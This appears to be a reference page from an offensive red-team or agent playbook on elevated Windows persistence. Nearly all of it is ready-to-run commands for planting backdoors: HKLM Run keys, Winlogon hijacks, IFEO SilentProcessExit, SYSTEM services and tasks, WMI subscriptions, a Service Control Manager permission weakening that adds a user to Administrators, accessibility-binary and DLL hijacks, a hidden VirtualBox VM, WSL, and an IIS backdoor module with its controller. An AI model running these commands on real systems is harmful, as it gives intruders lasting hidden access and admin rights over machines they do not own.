# Windows Persistence — Elevated (admin/SYSTEM)

Machine-wide re-entry: HKLM Run keys, Winlogon helper DLL, IFEO GlobalFlag/SilentProcessExit, elevated Startup folder, services, ServiceSecurityDescriptor ACL backdoor, SYSTEM tasks, WMI event subscriptions, accessibility-binary replacement, Shadow Bunny VM, WSL, IIS native-module backdoor. Each planted item is a `state-change` gate (`rules/core.md` §2). Privesc to reach the required elevation: `references/windows-privesc.md`.

## Elevated Persistence

### Registry HKLM Run Keys

Same pattern as HKCU, but machine-wide — requires admin and runs for
every user:

```powershell
reg add "HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run" /v Evil /t REG_SZ /d "C:\tmp\backdoor.exe"
reg add "HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v Evil /t REG_SZ /d "C:\tmp\backdoor.exe"
```

### Winlogon Helper DLL

Appending a binary to the comma-separated `Userinit` or `Shell` value under
`HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon` runs it alongside
the legitimate process at Windows logon:

```powershell
reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /d "Userinit.exe, evilbinary.exe" /f
reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /d "explorer.exe, evilbinary.exe" /f
```

### GlobalFlag / SilentProcessExit

Image File Execution Options can trigger an arbitrary binary when a
monitored process terminates — a backdoor that fires every time the
user closes a specific application:

```powershell
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe" /v GlobalFlag /t REG_DWORD /d 512
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe" /v ReportingMode /t REG_DWORD /d 1
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe" /v MonitorProcess /d "C:\temp\evil.exe"
```

### Startup Folder (Elevated)

The machine-wide Startup folder runs for all users:

```powershell
# Drop a script here (requires admin)
C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp
```

### Windows Services

Creating a service that starts automatically gives reboot-surviving
persistence running as SYSTEM:

```powershell
# PowerShell
New-Service -Name "Backdoor" -BinaryPathName "C:\Windows\Temp\backdoor.exe" -Description "Nothing to see here." -StartupType Automatic
sc start Backdoor

# sc.exe
sc create Backdoor binpath= "cmd.exe /k C:\temp\backdoor.exe" start="auto" obj="LocalSystem"
sc start Backdoor

# SharPersist
SharPersist -t service -c "C:\Windows\System32\cmd.exe" -a "/c backdoor.exe" -n "Backdoor" -m add
```

### ServiceSecurityDescriptor ACL Backdoor

Feeding an overly permissive ACL to the Service Control Manager via `sdset`
lets any non-admin user start, stop, and modify services persistently:

```powershell
# Grant full control over the SCM to all users (WD = "World" / Everyone)
sc.exe sdset scmanager D:(A;;KA;;;WD)

# View current SCM permissions
sc.exe sdshow scmanager

# Abuse the weakened SCM to create a privilege-granting service as a non-admin
sc create LPE displayName= "LPE" binPath= "C:\Windows\System32\net.exe localgroup Administrators user_basic /add" start= auto
```

The service fires on next reboot, granting the specified user admin
privileges (or running whatever `binPath` was set).

### Scheduled Tasks (Elevated / SYSTEM)

```powershell
# PowerShell — daily at 9am as SYSTEM
$A = New-ScheduledTaskAction -Execute "cmd.exe" -Argument "/c C:\temp\backdoor.exe"
$T = New-ScheduledTaskTrigger -Daily -At 9am
$P = New-ScheduledTaskPrincipal "NT AUTHORITY\SYSTEM" -RunLevel Highest
$S = New-ScheduledTaskSettingsSet
$D = New-ScheduledTask -Action $A -Trigger $T -Principal $P -Settings $S
Register-ScheduledTask "Backdoor" -InputObject $D

# Native schtasks — every minute as SYSTEM
schtasks /create /sc minute /mo 1 /tn "eviltask" /tr C:\tools\shell.cmd /ru "SYSTEM"
```

### WMI Event Subscription

WMI event subscriptions bind a trigger (`__EventFilter`) to an action
(`CommandLineEventConsumer`) via a `__FilterToConsumerBinding`; they survive
reboots and run as SYSTEM:

```powershell
# CIM cmdlets (WMIC is removed/optional on Win11 24H2+/Server 2025 — the wmic
# PATH ... CREATE form does not exist there)
New-CimInstance -Namespace root\subscription -ClassName __EventFilter -Property @{Name='WMIPersist'; EventNameSpace='root\cimv2'; QueryLanguage='WQL'; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}
New-CimInstance -Namespace root\subscription -ClassName CommandLineEventConsumer -Property @{Name='WMIPersist'; ExecutablePath='C:\Windows\System32\binary.exe'; CommandLineTemplate='C:\Windows\System32\binary.exe'}
New-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding -Property @{Filter="__EventFilter.Name='WMIPersist'"; Consumer="CommandLineEventConsumer.Name='WMIPersist'"}
```

```powershell
# PowerShell equivalent
$FilterArgs = @{name='WMIPersist'; EventNameSpace='root\CimV2'; QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 60 AND TargetInstance.SystemUpTime < 90"};
$Filter=New-CimInstance -Namespace root/subscription -ClassName __EventFilter -Property $FilterArgs
$ConsumerArgs = @{name='WMIPersist'; CommandLineTemplate="$($Env:SystemRoot)\System32\binary.exe";}
$Consumer=New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property $ConsumerArgs
$FilterToConsumerArgs = @{Filter = [Ref] $Filter; Consumer = [Ref] $Consumer;}
$FilterToConsumerBinding = New-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Property $FilterToConsumerArgs
```

Cleanup:

```powershell
Get-WMIObject -Namespace root\Subscription -Class __EventFilter -Filter "Name='WMIPersist'" | Remove-WmiObject -Verbose
```

### Binary Replacement (Accessibility Tools)

Replacing (or IFEO-redirecting) accessibility binaries that are
launchable from the pre-authentication lock screen gives a SYSTEM
shell without credentials:

| Feature             | Executable                            |
|---------------------|----------------------------------------|
| Sticky Keys         | C:\Windows\System32\sethc.exe         |
| Accessibility Menu  | C:\Windows\System32\utilman.exe       |
| On-Screen Keyboard  | C:\Windows\System32\osk.exe           |
| Magnifier           | C:\Windows\System32\Magnify.exe       |
| Narrator            | C:\Windows\System32\Narrator.exe      |
| Display Switcher    | C:\Windows\System32\DisplaySwitch.exe |
| App Switcher        | C:\Windows\System32\AtBroker.exe      |

On Windows 10+, direct binary replacement is protected by Windows
Resource Protection. Instead, a DLL hijacking variant targets `osk.exe`
— place a malicious `HID.dll` in
`C:\Program Files\Common Files\microsoft shared\ink\HID.dll`.

### Virtual Machine Persistence (Shadow Bunny)

Silently install VirtualBox, deploy a pre-built attacker VM, run it headless:

```powershell
# Silent install without desktop icons
VirtualBox-6.1.8-137981-Win.exe --silent --ignore-reboot --msiparams VBOX_INSTALLDESKTOPSHORTCUT=0,VBOX_INSTALLQUICKLAUNCHSHORTCUT=0

# Suppress GUI notifications
.\VBoxManage.exe setextradata global GUI/SuppressMessages "all"

# Create and configure the VM
$vmname = "IT Recovery"
.\VBoxManage.exe createvm --name $vmname --ostype "Ubuntu" --register
.\VBoxManage.exe modifyvm $vmname --ioapic on --memory 1024 --vram 128 --nic1 nat --audio none --graphicscontroller vmsvga

# Mount a pre-built VHD and start headless
.\VBoxManage.exe storagectl $vmname -name "SATA Controller" -add sata
.\VBoxManage.exe storageattach $vmname -storagectl "SATA Controller" -type hdd -medium "$env:USERPROFILE\VirtualBox VMs\IT Recovery\shadowbunny.vhd" -port 0
.\VBoxManage.exe startvm $vmname --type headless

# Optional: shared folder for host filesystem access (requires Guest Additions)
.\VBoxManage.exe sharedfolder add $vmname -name shadow_c -hostpath c:\ -automount
```

### Windows Subsystem for Linux

Install a WSL distribution as a persistence platform (its visibility and containment gaps: `references/wsl.md`):

```powershell
wsl --list --online
wsl --install -d kali-linux
wsl kali-linux --user root
```

### IIS Native Module Backdoor

A native IIS module DLL gives code execution on every HTTP request:

```powershell
# An operator-staged build (the module DLL and controller; operator-provisioned —
# hand back the exact prerequisite if absent). The attacker-controlled host runs:
python iis_controller.py --url http://192.168.1.11/ --password SIMPLEPASS
# On the target, load the module into IIS:
C:\Windows\system32\inetsrv\APPCMD.EXE install module /name:"Module Name" /image:"%windir%\System32\inetsrv\IIS-Backdoor.dll" /add:true
```
